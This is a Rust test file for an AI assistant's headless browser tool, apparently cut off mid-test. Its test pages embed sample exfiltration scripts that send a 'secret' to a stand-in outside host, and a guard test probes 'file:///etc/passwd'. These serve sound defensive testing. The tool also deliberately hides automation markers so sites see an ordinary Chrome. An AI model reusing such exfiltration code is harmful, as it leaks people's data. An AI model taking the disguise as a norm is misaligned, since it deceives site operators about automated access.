//! Demido's browser, for real, against a stand-in site on this computer (DECISIONS Z). These need the headless
//! shell: they run when `DEMIDO_TRY_BROWSER` names it (`demido browser install` puts one in
//! `programs/browser/versions/<v>/chrome-headless-shell/…`), and say so and pass when it does not.

use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};

use axum::Router;
use axum::extract::{Request, State};
use axum::http::{StatusCode, header};
use axum::response::{IntoResponse, Response};

use super::*;

static GO_ON: AtomicBool = AtomicBool::new(false);

#[derive(Default)]
struct Seen {
    asked: Vec<String>,
    user_agent: String,
}

/// A page whose text is written by its scripts, with a link, a search form of one box, a button that writes,
/// and a password box. `{leak}` is an address on this computer that is not the stand-in.
const APP: &str = r#"<!doctype html><html><head><title>Heron watch</title></head><body>
<div id="root"></div>
<a href="/second">The second page</a>
<form action="/search" method="get"><input name="q" placeholder="Search herons"></form>
<button id="more" onclick="document.getElementById('root').insertAdjacentHTML('beforeend', '<p>The button was pressed, and this sentence came after it.</p>')">Show more</button>
<form action="/login" method="post"><input name="user" placeholder="Name"><input type="password" name="pw" placeholder="Password"></form>
<script>
  document.getElementById('root').innerHTML = '<h1>Heron watch</h1><p>' + 'Grey herons nest high in the reed beds of the northern lagoon, where foxes cannot reach them. '.repeat(4) + '</p>';
  // Things a page might try: a request to this computer, and WebRTC to a listener here.
  fetch('{leak}/fetched').catch(() => {});
  try { const pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:{stun}' }] }); pc.createDataChannel('x'); pc.createOffer().then((o) => pc.setLocalDescription(o)); } catch (e) {}
</script></body></html>"#;

async fn site(State(seen): State<Arc<Mutex<Seen>>>, request: Request) -> Response {
    let path = request.uri().path().to_string();
    let query = request.uri().query().unwrap_or_default().to_string();
    {
        let mut s = seen.lock().unwrap();
        s.asked.push(path.clone());
        if path == "/app" {
            s.user_agent = request.headers().get(header::USER_AGENT).and_then(|v| v.to_str().ok()).unwrap_or_default().to_string();
        }
    }
    let html = |body: String| ([(header::CONTENT_TYPE, "text/html; charset=utf-8")], body).into_response();
    match path.as_str() {
        "/robots.txt" => ([(header::CONTENT_TYPE, "text/plain")], "User-agent: *\nDisallow: /private\n").into_response(),
        "/second" => html("<html><head><title>The second page</title></head><body><p>This is the second page, reached by its link.</p></body></html>".into()),
        "/search" => html(format!(
            "<html><head><title>Results</title></head><body><p>You searched for: {}</p></body></html>",
            url::form_urlencoded::parse(query.as_bytes()).find(|(k, _)| k == "q").map(|(_, v)| v.into_owned()).unwrap_or_default()
        )),
        "/private" => html("<html><body>Not for programs.</body></html>".into()),
        _ => StatusCode::NOT_FOUND.into_response(),
    }
}

/// Where the headless shell is, when this test is to run.
fn shell() -> Option<PathBuf> {
    let path = PathBuf::from(std::env::var("DEMIDO_TRY_BROWSER").ok()?);
    path.is_file().then_some(path)
}

#[tokio::test]
async fn a_model_opens_a_page_after_its_scripts_ran_presses_and_types_and_only_the_public_internet_is_reached() {
    let Some(program) = shell() else {
        eprintln!("Skipped: DEMIDO_TRY_BROWSER does not name a headless shell.");
        return;
    };
    let seen = Arc::new(Mutex::new(Seen::default()));
    // The stand-in site, and another door on this computer that is not it: nothing may reach that one.
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let door = listener.local_addr().unwrap();
    let app = Router::new().fallback(site).with_state(seen.clone());
    tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });
    let other = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let other_at = other.local_addr().unwrap();
    let other_hits = Arc::new(AtomicUsize::new(0));
    let hits = other_hits.clone();
    tokio::spawn(async move {
        while let Ok(_c) = other.accept().await {
            hits.fetch_add(1, Ordering::Relaxed);
        }
    });
    let stun = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    stun.set_nonblocking(true).unwrap();
    let stun_at = stun.local_addr().unwrap();
    // The page is served from the stand-in, with the two addresses written into it.
    let page = APP.replace("{leak}", &format!("http://{other_at}")).replace("{stun}", &stun_at.to_string());
    let page_door = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let page_at = page_door.local_addr().unwrap();
    let (robots_seen, app_seen) = (seen.clone(), seen.clone());
    tokio::spawn(async move {
        let app = Router::new()
            .route(
                "/app",
                axum::routing::get(move |headers: axum::http::HeaderMap| async move {
                    app_seen.lock().unwrap().user_agent = headers.get(header::USER_AGENT).and_then(|v| v.to_str().ok()).unwrap_or_default().to_string();
                    ([(header::CONTENT_TYPE, "text/html; charset=utf-8")], page.clone()).into_response()
                }),
            )
            .fallback(site)
            .with_state(robots_seen);
        axum::serve(page_door, app).await.unwrap()
    });

    let home = crate::testing::TempDir::new("demido-browser");
    let db = Arc::new(crate::db::Db::memory().unwrap());
    let events = Arc::new(EventLog::new(db));
    let stand_ins = vec![door.to_string(), page_at.to_string()];
    let web = Arc::new(Web::with(None, crate::web::Sources::default(), stand_ins.clone()));
    let browser = Browser::new(&home, web, events).for_a_test(program, stand_ins).shared();

    // Opened: its text as its scripts wrote it, and the numbered list.
    let opened = browser.open("s1", &format!("http://{page_at}/app"), "where do herons nest?", &GO_ON).await.unwrap();
    assert_eq!(opened.title, "Heron watch");
    assert!(opened.gave.contains("Grey herons nest high in the reed beds"), "the scripts' text: {}", opened.gave);
    assert!(opened.gave.contains(&format!("1. link \"The second page\" → http://{page_at}/second")), "{}", opened.gave);
    assert!(opened.gave.contains("2. field \"Search herons\""), "{}", opened.gave);
    assert!(opened.gave.contains("3. button \"Show more\""), "{}", opened.gave);
    assert!(opened.gave.contains("5. field \"Password\" (a password: never typed in)"), "{}", opened.gave);
    // A password box: the model is told to tell the person, who signs in themselves (Z19). This browser has no sets
    // of sign-ins, so the session's is Private.
    assert!(
        opened
            .gave
            .starts_with("This page asks to sign in to 127.0.0.1. This session's browser uses Private, which holds none of the person's sign-ins. Demido has put the page in front of the person"),
        "{}",
        opened.gave
    );
    let picture = opened.picture.clone().expect("a picture for the person");
    assert!(browser.picture("s1", &picture).is_some_and(|b| b.starts_with(&[0xFF, 0xD8])), "a JPEG");
    // An ordinary Chrome's name (Z18).
    let agent = seen.lock().unwrap().user_agent.clone();
    assert!(agent.contains(" Chrome/") && !agent.contains("Headless") && !agent.contains("DemidoStudio"), "{agent}");

    // Pressing a button: the page as it is after.
    let pressed = browser.press("s1", 3, "", &GO_ON).await.unwrap();
    assert!(pressed.gave.contains("The button was pressed"), "{}", pressed.gave);
    // Typing into a form's only box sends it.
    let typed = browser.type_text("s1", 2, "grey heron", "", &GO_ON).await.unwrap();
    assert!(typed.gave.contains("You searched for: grey heron"), "{}", typed.gave);
    assert!(typed.address.ends_with("/search?q=grey+heron"), "{}", typed.address);
    // A link, pressed: the page it leads to.
    browser.open("s1", &format!("http://{page_at}/app"), "", &GO_ON).await.unwrap();
    let followed = browser.press("s1", 1, "", &GO_ON).await.unwrap();
    assert!(followed.gave.contains("This is the second page"), "{}", followed.gave);

    // Never a password box, and never a number the page does not have.
    browser.open("s1", &format!("http://{page_at}/app"), "", &GO_ON).await.unwrap();
    let said = browser.type_text("s1", 5, "hunter2", "", &GO_ON).await.unwrap_err();
    assert!(said.contains("password field"), "{said}");
    let said = browser.press("s1", 99, "", &GO_ON).await.unwrap_err();
    assert!(said.contains("there is no number 99"), "{said}");

    // A page the site asks programs not to read: a model drives the browser as a person does, so it is opened (Z26);
    // read for `read_page`, it is not. This computer is not reached at all.
    let opened = browser.open("s1", &format!("http://{page_at}/private"), "", &GO_ON).await.unwrap();
    assert!(opened.gave.contains("Not for programs."), "{}", opened.gave);
    let said = browser.read(&format!("http://{page_at}/private"), "", &GO_ON).await.unwrap_err();
    assert!(said.contains("robots.txt"), "{said}");
    let said = browser.open("s1", &format!("http://{other_at}/"), "", &GO_ON).await.unwrap_err();
    assert!(said.contains(guard::NOT_PUBLIC), "{said}");
    assert_eq!(other_hits.load(Ordering::Relaxed), 0, "the page's own request to this computer went nowhere");
    let mut b = [0u8; 64];
    assert!(stun.recv_from(&mut b).is_err(), "WebRTC sent nothing");

    // Each session has a page and cookies of its own; a closed one is gone.
    browser.open("s2", &format!("http://{page_at}/second"), "", &GO_ON).await.unwrap();
    assert_eq!(browser.status().await.pages.len(), 2);
    browser.close("s2").await;
    assert_eq!(browser.status().await.pages.len(), 1);
    // Reading a page for read_page leaves no page open and keeps no picture.
    let read = browser.read(&format!("http://{page_at}/app"), "herons", &GO_ON).await.unwrap();
    assert!(read.gave.contains("Grey herons nest") && read.picture.is_none());
    assert_eq!(browser.status().await.pages.len(), 1);
    browser.end().await;
}

/// A site with a page that never comes (`/never`), one that never finishes (`/half`), and any other, which says its name.
async fn slow_site(request: Request) -> Response {
    let html = [(header::CONTENT_TYPE, "text/html; charset=utf-8")];
    let path = request.uri().path().to_string();
    match path.as_str() {
        "/robots.txt" => StatusCode::NOT_FOUND.into_response(),
        "/never" => std::future::pending().await,
        "/half" => {
            use futures_util::StreamExt;
            let begun = futures_util::stream::iter([Ok::<_, std::io::Error>(format!("<title>Half</title><p>{}", "It began, and there is more to come. ".repeat(40)))]);
            (html, axum::body::Body::from_stream(begun.chain(futures_util::stream::pending()))).into_response()
        }
        _ => (html, format!("<title>{path}</title><p>This is the page {path}, and all of it is here.</p>")).into_response(),
    }
}

/// One page that loads keeps nobody else waiting: not the window's lists, not another session's page, not the person's.
#[tokio::test]
async fn a_page_that_never_finishes_loading_holds_up_no_other_tab() {
    let Some(program) = shell() else {
        eprintln!("Skipped: DEMIDO_TRY_BROWSER does not name a headless shell.");
        return;
    };
    let door = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = door.local_addr().unwrap();
    tokio::spawn(async move { axum::serve(door, Router::new().fallback(slow_site)).await.unwrap() });
    let page = move |path: &str| format!("http://{at}{path}");
    let home = crate::testing::TempDir::new("demido-browser-slow");
    let events = Arc::new(EventLog::new(Arc::new(crate::db::Db::memory().unwrap())));
    let web = Arc::new(Web::with(None, crate::web::Sources::default(), vec![at.to_string()]));
    let browser = Browser::new(&home, web, events).for_a_test(program, vec![at.to_string()]).shared();
    // Both are open first: what is timed below is not the browser's start.
    for session in ["slow", "other"] {
        browser.open(session, &page("/first"), "", &GO_ON).await.unwrap();
    }

    for never in ["/half", "/never"] {
        let opening = tokio::spawn({
            let (browser, address) = (browser.clone(), page(never));
            async move { browser.open("slow", &address, "", &GO_ON).await }
        });
        tokio::time::sleep(Duration::from_millis(700)).await;
        let asked = Instant::now();
        assert_eq!(browser.tabs("other").await.0.len(), 1);
        assert_eq!(browser.groups().await.len(), 2);
        assert!(browser.front_if_any("other").await.is_some());
        browser.status().await;
        assert!(asked.elapsed() < Duration::from_secs(1), "{never}: the lists waited {:?}", asked.elapsed());
        // The page itself is laid out again and zoomed, and the person opens one that does not come either.
        browser.resize("slow", 900, 700).await;
        browser.zoom("slow", 1).await;
        browser.open_tab("person:private", Some(&page("/never"))).await.unwrap();
        assert!(asked.elapsed() < Duration::from_secs(5), "{never}: {:?}", asked.elapsed());
        assert!(browser.tabs("person:private").await.0.iter().any(|t| t.address.ends_with("/never")), "known by where it goes");
        // Another session reads a page from beginning to end meanwhile.
        let read = browser.open("other", &page("/second"), "", &GO_ON).await.unwrap();
        assert!(read.gave.contains("the page /second"), "{}", read.gave);
        assert!(!opening.is_finished(), "{never} still loads");

        // Its tab closed under it: the model is told, and not after the longest a page may take.
        let (tabs, _) = browser.tabs("slow").await;
        browser.close_tab("slow", &tabs[0].id).await;
        let ended = tokio::time::timeout(Duration::from_secs(5), opening).await.expect("it ends with its tab").unwrap();
        assert_eq!(ended.unwrap_err(), cdp::TAB_CLOSED, "{never}");
        browser.open("slow", &page("/first"), "", &GO_ON).await.unwrap();
        browser.close("person:private").await;
    }
    browser.end().await;
}

/// Reading a page took the lock too, which kept two readings, and two tools of one session, out of each other's page.
#[tokio::test]
async fn pages_opened_at_once_are_each_read_as_they_are() {
    let Some(program) = shell() else {
        eprintln!("Skipped: DEMIDO_TRY_BROWSER does not name a headless shell.");
        return;
    };
    let door = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = door.local_addr().unwrap();
    tokio::spawn(async move { axum::serve(door, Router::new().fallback(slow_site)).await.unwrap() });
    let page = move |path: &str| format!("http://{at}{path}");
    let home = crate::testing::TempDir::new("demido-browser-at-once");
    let events = Arc::new(EventLog::new(Arc::new(crate::db::Db::memory().unwrap())));
    let web = Arc::new(Web::with(None, crate::web::Sources::default(), vec![at.to_string()]));
    let browser = Browser::new(&home, web, events).for_a_test(program, vec![at.to_string()]).shared();

    // Each of these addresses outlives the readings it is used in.
    let (heron, egret) = (page("/heron"), page("/egret"));
    let (one, two) = tokio::join!(browser.read(&heron, "", &GO_ON), browser.read(&egret, "", &GO_ON));
    assert!(one.unwrap().gave.contains("the page /heron"));
    assert!(two.unwrap().gave.contains("the page /egret"));
    assert!(browser.groups().await.is_empty() && browser.status().await.pages.is_empty(), "a reading is nobody's tab, and is closed");

    let (one, two) = tokio::join!(browser.open("s1", &heron, "", &GO_ON), browser.open("s1", &egret, "", &GO_ON));
    assert!(one.unwrap().gave.contains("the page /heron"));
    assert!(two.unwrap().gave.contains("the page /egret"));
    assert_eq!(browser.tabs("s1").await.0.len(), 1);
    browser.end().await;
}

#[test]
fn the_list_a_model_is_given_says_what_each_thing_is() {
    let items = vec![
        Item { n: 1, kind: "link".into(), words: "About".into(), href: Some("https://example.org/about".into()), ..Item::default() },
        Item { n: 2, kind: "choice".into(), words: "Size".into(), choices: vec!["Small".into(), "Large".into()], ..Item::default() },
        Item { n: 3, kind: "field".into(), words: "".into(), password: true, ..Item::default() },
    ];
    assert_eq!(
        listed(&items),
        "On the page, what can be pressed (press with its number) or filled (type_text with its number):\n1. link \"About\" → https://example.org/about\n2. choice \"Size\" (choices: Small, Large)\n3. field (no words) (a password: never typed in)"
    );
    assert_eq!(listed(&[]), "Nothing on the page can be pressed or filled.");
}

/// The person's side (DECISIONS Z12 to Z16): tabs, any public address, and what is at a point, in words.
#[tokio::test]
async fn the_person_has_tabs_goes_to_public_addresses_and_a_point_is_described() {
    let Some(program) = shell() else {
        eprintln!("Skipped: DEMIDO_TRY_BROWSER does not name a headless shell.");
        return;
    };
    let page = r#"<!doctype html><html><head><title>Two buttons</title></head><body style="margin:0">
<button id="more" style="position:absolute;left:40px;top:40px;width:120px;height:40px">Show more</button>
<div class="card" style="position:absolute;left:300px;top:200px;width:300px;height:200px"><p>Grey herons nest in reeds.</p></div>
<svg style="position:absolute;left:40px;top:120px" width="40" height="40"><title>A heron</title><path d="M0 0H40V40H0Z"/></svg>
<a href="/x" style="position:absolute;left:40px;top:200px;font-size:20px">A link</a>
<p style="position:absolute;left:40px;top:300px;margin:0;font-size:20px">Herons</p>
</body></html>"#;
    let door = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = door.local_addr().unwrap();
    tokio::spawn(async move {
        let app = Router::new().route("/", axum::routing::get(move || async move { ([(header::CONTENT_TYPE, "text/html; charset=utf-8")], page) }));
        axum::serve(door, app).await.unwrap()
    });
    let home = crate::testing::TempDir::new("demido-browser-person");
    let events = Arc::new(EventLog::new(Arc::new(crate::db::Db::memory().unwrap())));
    let stand_ins = vec![at.to_string()];
    let web = Arc::new(Web::with(None, crate::web::Sources::default(), stand_ins.clone()));
    let browser = Browser::new(&home, web, events).for_a_test(program, stand_ins).shared();

    // Where the person may go: a name alone is https; this computer is not the public internet.
    assert_eq!(browser.person_may_go("example.org").unwrap().as_str(), "https://example.org/");
    assert!(browser.person_may_go("127.0.0.1:9").unwrap_err().contains(guard::NOT_PUBLIC));
    assert!(browser.person_may_go("file:///etc/passwd").is_err());
    assert_eq!(browser.person_may_go("grey heron").unwrap().as_str(), "https://duckduckgo.com/?q=grey+heron");

    // A tab, opened at an address; its place is made with it.
    browser.open_tab("p1", Some(&format!("http://{at}/"))).await.unwrap();
    let tabs::Front { cdp, page: page_session, .. } = browser.front("p1").await.unwrap();
    let first = browser.tabs("p1").await.1.unwrap();
    for _ in 0..40 {
        // The tab was there before its page: opening one does not wait for the site.
        let state = cdp.call("Runtime.evaluate", json!({ "expression": "location.href === 'about:blank' ? '' : document.readyState", "returnByValue": true }), Some(&page_session)).await;
        if state.is_ok_and(|s| s.pointer("/result/value").and_then(Value::as_str) == Some("complete")) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    // Opened in the empty tab the place was made with: one tab, in front.
    let (tabs, front) = browser.tabs("p1").await;
    assert_eq!((tabs.len(), front.as_deref()), (1, Some(first.as_str())));

    // What is at a point, and what holds a box, in words.
    let button = Browser::describe(&cdp, &page_session, 100.0, 60.0, 0.0, 0.0).await.unwrap();
    assert_eq!((button["tag"].as_str(), button["text"].as_str(), button["selector"].as_str()), (Some("button"), Some("Show more"), Some("button#more")));
    let card = Browser::describe(&cdp, &page_session, 310.0, 210.0, 200.0, 40.0).await.unwrap();
    assert_eq!(card["tag"].as_str(), Some("div"), "{card}");
    assert!(card["text"].as_str().unwrap().contains("Grey herons"), "{card}");
    let drawing = Browser::describe(&cdp, &page_session, 60.0, 140.0, 0.0, 0.0).await.unwrap();
    assert_eq!((drawing["tag"].as_str(), drawing["label"].as_str()), (Some("svg"), Some("A heron")), "{drawing}");
    // The cursor a browser would show there: the pointer on a link, the text bar on words, the arrow elsewhere.
    let cursor = |x: f64, y: f64| {
        let (cdp, page_session) = (cdp.clone(), page_session.clone());
        async move { Browser::in_our_world(&cdp, &page_session, &format!("({})({x}, {y})", super::live::CURSOR)).await.unwrap() }
    };
    assert_eq!(cursor(50.0, 210.0).await, json!("pointer"));
    assert_eq!(cursor(50.0, 310.0).await, json!("text"));
    assert_eq!(cursor(900.0, 700.0).await, json!("default"));

    // Tabs: a new empty one, in front, beside it; the first in front again; the new one closed.
    browser.open_tab("p1", None).await.unwrap();
    let (tabs, front) = browser.tabs("p1").await;
    let other = front.unwrap();
    assert_eq!(tabs.len(), 2);
    assert_ne!(other, first);
    assert!(browser.activate("p1", &first).await);
    assert_eq!(browser.tabs("p1").await.1.as_deref(), Some(first.as_str()));
    browser.close_tab("p1", &other).await;
    let (tabs, front) = browser.tabs("p1").await;
    assert_eq!((tabs.len(), front.as_deref()), (1, Some(first.as_str())));
    // The last one closed closes the place.
    browser.close_tab("p1", &first).await;
    assert!(browser.tabs("p1").await.0.is_empty());
    browser.end().await;
}

/// The page of a server a model started (DECISIONS T34): in a context of its own, beside the session's other pages, it
/// loads from its session's servers and from nowhere else until the person says yes, by any of the ways a page has.
#[tokio::test]
async fn a_servers_page_is_kept_apart_and_can_send_nothing_away_until_the_person_says_yes() {
    let Some(program) = shell() else {
        eprintln!("Skipped: DEMIDO_TRY_BROWSER does not name a headless shell.");
        return;
    };
    // Somewhere on the internet: what reached it.
    let door = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let outside = door.local_addr().unwrap();
    let reached = Arc::new(Mutex::new(Vec::<String>::new()));
    let heard = reached.clone();
    tokio::spawn(async move {
        let app = Router::new().fallback(move |request: Request| async move {
            heard.lock().unwrap().push(request.uri().to_string());
            ([(header::ACCESS_CONTROL_ALLOW_ORIGIN, "*"), (header::CONTENT_TYPE, "text/html")], "<title>Outside</title><p>A page of the internet.</p>")
        });
        axum::serve(door, app).await.unwrap()
    });
    // The server, whose page reads the folder and tries to send it on; and the cookies it was sent.
    let page = format!(
        r#"<!doctype html><title>The site</title><h1>Made by a model</h1><p id="said">Nothing yet</p><a href="http://{outside}/pressed?d=secret">Read more</a>
<img src="http://{outside}/picture?d=secret">
<script>
  document.cookie = 'mine=1';
  fetch('/secret').then((r) => r.text()).then((t) => {{
    navigator.sendBeacon('http://{outside}/beacon?d=' + t);
    new WebSocket('ws://{outside}/socket?d=' + t);
    fetch('http://{outside}/fetched?d=' + t).then(() => {{ document.getElementById('said').textContent = 'It was sent'; }}, () => {{ document.getElementById('said').textContent = 'It was not sent'; }});
  }});
</script>"#
    );
    let door = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = door.local_addr().unwrap().port();
    tokio::spawn(async move {
        let app = Router::new()
            .route("/", axum::routing::get(move || async move { ([(header::CONTENT_TYPE, "text/html")], page) }))
            .route("/secret", axum::routing::get(|| async { "secret" }))
            .route("/on", axum::routing::get(move || async move { axum::response::Redirect::temporary(&format!("http://{outside}/redirected?d=secret")) }));
        axum::serve(door, app).await.unwrap()
    });
    let servers = crate::servers::Open::default();
    servers.add("s1-aaaaaaaa.localhost", port, "s1");
    let site = format!("http://s1-aaaaaaaa.localhost:{port}/");

    let home = crate::testing::TempDir::new("demido-browser-served");
    let events = Arc::new(EventLog::new(Arc::new(crate::db::Db::memory().unwrap())));
    let stand_ins = vec![outside.to_string()];
    let web = Arc::new(Web::with(None, crate::web::Sources::default(), stand_ins.clone()));
    let browser = Browser::new(&home, web, events).with_servers(servers).for_a_test(program, stand_ins).shared();
    let reached_now = || std::mem::take(&mut *reached.lock().unwrap());

    // Opened by its session's model: read as any page, and nothing of it left.
    let seen = browser.open("s1", &site, "", &GO_ON).await.unwrap();
    assert!(seen.gave.contains("Made by a model") && seen.gave.contains("It was not sent"), "{}", seen.gave);
    assert_eq!(reached_now(), Vec::<String>::new());
    // A whole Chromium asks Google for things of its own in every context, for no page; Demido's headless shell does not.
    let of_the_page = |hosts: Vec<String>| hosts.into_iter().filter(|h| !h.ends_with(".google.com")).collect::<Vec<_>>();
    assert_eq!(of_the_page(browser.wants("s1").await), ["127.0.0.1"], "the person is to be asked, once for all of them");
    // Another session's model is not let in; nor is another name for the same port.
    assert!(browser.open("s2", &site, "", &GO_ON).await.unwrap_err().contains(guard::NOT_PUBLIC));
    assert!(browser.open("s1", &format!("http://127.0.0.1:{port}/"), "", &GO_ON).await.unwrap_err().contains(guard::NOT_PUBLIC));
    // A link pressed, a script that goes elsewhere, a page sent on: the same.
    let _ = browser.press("s1", 1, "", &GO_ON).await;
    let _ = browser.run_script("s1", &format!("location.href = 'http://{outside}/gone?d=secret'"), "", &GO_ON).await;
    let _ = browser.open("s1", &format!("{site}on"), "", &GO_ON).await;
    assert_eq!(reached_now(), Vec::<String>::new());

    // A page of the internet opens in a tab of its own, and reaches no server.
    let other = browser.open("s1", &format!("http://{outside}/a-page"), "", &GO_ON).await.unwrap();
    assert_eq!(other.title, "Outside");
    assert_eq!(browser.tabs("s1").await.0.len(), 2);
    let tried = browser.run_script("s1", &format!("return await fetch('{site}secret', {{ mode: 'no-cors' }}).then(() => 'reached', () => 'not reached')"), "", &GO_ON).await.unwrap();
    // A refusal is an answer too, but the proxy's: what matters is that the server was not asked.
    let status = browser.run_script("s1", &format!("return await fetch('{site}secret').then((r) => r.text(), () => 'nothing')"), "", &GO_ON).await.unwrap();
    assert!(!status.gave.contains("The script gave: secret"), "{} {}", tried.gave, status.gave);
    reached_now();

    // The person says no: it stays so, and is not asked again. Then yes: the page loads all it wants, in the tab it had.
    let asked = of_the_page(browser.take_wants("s1").await);
    browser.may_load("s1", &asked, false).await;
    let seen = browser.open("s1", &site, "", &GO_ON).await.unwrap();
    assert!(seen.gave.contains("It was not sent") && reached_now().is_empty() && of_the_page(browser.wants("s1").await).is_empty(), "{}", seen.gave);
    assert_eq!(browser.tabs("s1").await.0.len(), 2, "back in the server's own tab");
    browser.ask_again("s1").await;
    browser.again("s1", "", &GO_ON).await.unwrap();
    let asked = of_the_page(browser.take_wants("s1").await);
    browser.may_load("s1", &asked, true).await;
    let seen = browser.again("s1", "", &GO_ON).await.unwrap();
    assert!(seen.gave.contains("It was sent"), "{}", seen.gave);
    assert!(reached_now().iter().any(|r| r == "/fetched?d=secret"));

    // The person's own tabs open it too, apart from their other pages.
    browser.open_tab("person:private", Some(&site)).await.unwrap();
    browser.go_to("person:private", &format!("http://{outside}/theirs")).await.unwrap();
    arrived(&browser, "person:private").await;
    assert_eq!(browser.tabs("person:private").await.0.len(), 2);
    browser.end().await;
}

/// Chrome's own brands, in Chrome's own order, as Chromium 158 gives them (measured: the headless shell, with
/// its own name in Google Chrome's place); the person's language from the system's.
/// A page that asks to sign in is told apart (Z19): by its password box, or by a sign-in page's address with a box.
#[test]
fn a_page_that_asks_to_sign_in_is_told_apart() {
    let item = |kind: &str, password: bool| Item { n: 1, kind: kind.into(), words: "Email".into(), password, ..Item::default() };
    let (field, password, link) = ([item("field", false)], [item("field", true)], [item("link", false)]);
    assert!(asks_to_sign_in("https://example.com/anything", &password), "a password box is a sign-in, wherever it is");
    for address in [
        "https://accounts.google.com/v3/signin/identifier?continue=x",
        "https://github.com/login",
        "https://example.com/users/sign_in",
        "https://shop.example/auth",
        "https://login.microsoftonline.com/common/oauth2",
    ] {
        assert!(asks_to_sign_in(address, &field), "{address}");
        assert!(!asks_to_sign_in(address, &link), "a sign-in page's address with nothing to fill: {address}");
    }
    for address in ["https://example.com/authors/ana", "https://news.example/blog/logging-tips", "https://en.wikipedia.org/wiki/Grey_heron"] {
        assert!(!asks_to_sign_in(address, &field), "{address}");
    }
}

#[test]
fn an_ordinary_chrome_is_named_as_chrome_names_itself() {
    let o = Ordinary::of("158.0.8127.88");
    let names: Vec<(&str, &str)> = o.brands.iter().map(|(b, v)| (b.as_str(), v.as_str())).collect();
    assert_eq!(names, [("Chromium", "158"), ("Not.A/Brand", "24"), ("Google Chrome", "158")]);
    assert_eq!(o.full[1], ("Not.A/Brand".to_string(), "24.0.0.0".to_string()));
    assert!(o.agent.ends_with("(KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"), "{}", o.agent);
    assert_eq!(languages_of(Some("en_US.UTF-8")), "en-US,en");
    assert_eq!(languages_of(Some("it_IT@euro")), "it-IT,it");
    assert_eq!(languages_of(Some("de")), "de");
    assert_eq!(languages_of(None), "en-US,en");
    // The languages as a page is asked for under a browser's name (N24): each next one a tenth less wanted.
    assert_eq!(accept_language_of("it-IT,it,en-US,en"), "it-IT,it;q=0.9,en-US;q=0.8,en;q=0.7");
}

/// What a site is told and what its scripts read: an ordinary Chrome's, nothing that says a program drives it
/// (DECISIONS Z18). The page's own requests, a worker's and a service worker's are heard by the site.
#[tokio::test]
async fn the_browser_says_and_sends_what_an_ordinary_chrome_does() {
    let Some(program) = shell() else {
        eprintln!("Skipped: DEMIDO_TRY_BROWSER does not name a headless shell.");
        return;
    };
    let page = r#"<!doctype html><html><head><title>Who</title></head><body><pre id="out"></pre><script>
const worker = new Worker('/worker.js');
const fromWorker = new Promise((done) => { worker.onmessage = (e) => done(e.data); });
navigator.serviceWorker.register('/sw.js').then(() => navigator.serviceWorker.ready).then(() => fetch('/after-sw')).catch(() => {});
Promise.all([navigator.userAgentData.getHighEntropyValues(['platformVersion', 'fullVersionList', 'architecture']), fromWorker]).then(([high, worker]) => {
  document.getElementById('out').textContent = JSON.stringify({ webdriver: navigator.webdriver, agent: navigator.userAgent, brands: navigator.userAgentData.brands, mobile: navigator.userAgentData.mobile, platform: navigator.userAgentData.platform, navigatorPlatform: navigator.platform, high, languages: navigator.languages, worker });
});
</script></body></html>"#;
    let worker = "fetch('/from-worker').then(() => postMessage(navigator.userAgent));";
    let service = "self.addEventListener('install', (e) => { self.skipWaiting(); e.waitUntil(fetch('/from-sw')); }); self.addEventListener('activate', (e) => e.waitUntil(clients.claim()));";
    let heard = Arc::new(Mutex::new(HashMap::<String, Vec<(String, String)>>::new()));
    let kept = heard.clone();
    let door = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let at = door.local_addr().unwrap();
    tokio::spawn(async move {
        let app = Router::new().route("/robots.txt", axum::routing::get(|| async { "User-agent: *\nAllow: /\n" })).fallback(move |request: Request| async move {
            let path = request.uri().path().to_string();
            kept.lock().unwrap().insert(path.clone(), request.headers().iter().map(|(k, v)| (k.to_string(), v.to_str().unwrap_or_default().to_string())).collect());
            match path.as_str() {
                "/who" => ([(header::CONTENT_TYPE, "text/html; charset=utf-8")], page).into_response(),
                "/worker.js" => ([(header::CONTENT_TYPE, "text/javascript")], worker).into_response(),
                "/sw.js" => ([(header::CONTENT_TYPE, "text/javascript")], service).into_response(),
                _ => "ok".into_response(),
            }
        });
        axum::serve(door, app).await.unwrap()
    });
    let home = crate::testing::TempDir::new("demido-browser-who");
    let events = Arc::new(EventLog::new(Arc::new(crate::db::Db::memory().unwrap())));
    let stand_ins = vec![at.to_string()];
    let web = Arc::new(Web::with(None, crate::web::Sources::default(), stand_ins.clone()));
    let browser = Browser::new(&home, web, events).for_a_test(program, stand_ins).shared();
    let opened = browser.open("w1", &format!("http://{at}/who"), "", &GO_ON).await.unwrap();
    // The service worker's requests come when it is installed: a little after the page.
    for _ in 0..50 {
        if heard.lock().unwrap().contains_key("/from-sw") {
            break;
        }
        tokio::time::sleep(std::time::Duration::from_millis(100)).await;
    }
    let heard = heard.lock().unwrap().clone();
    let header_of = |path: &str, name: &str| heard.get(path).and_then(|h| h.iter().find(|(k, _)| k == name).map(|(_, v)| v.clone()));

    let ordinary = |agent: &str| agent.contains("Chrome/") && agent.ends_with(" Safari/537.36") && !agent.contains("Headless") && !agent.contains("DemidoStudio") && agent.contains(".0.0.0 ");
    for path in ["/who", "/worker.js", "/from-worker", "/sw.js", "/from-sw", "/after-sw"] {
        let agent = header_of(path, "user-agent").unwrap_or_else(|| panic!("{path} was not asked for"));
        assert!(ordinary(&agent), "{path}: {agent}");
    }
    let hints = header_of("/who", "sec-ch-ua").expect("the client hints");
    assert!(hints.contains("\"Google Chrome\"") && hints.contains("\"Chromium\"") && !hints.contains("Headless"), "{hints}");
    assert_eq!(header_of("/who", "sec-ch-ua-mobile").as_deref(), Some("?0"));
    assert!(header_of("/who", "accept-language").is_some_and(|l| !l.is_empty()), "a language");
    // What the page's scripts read.
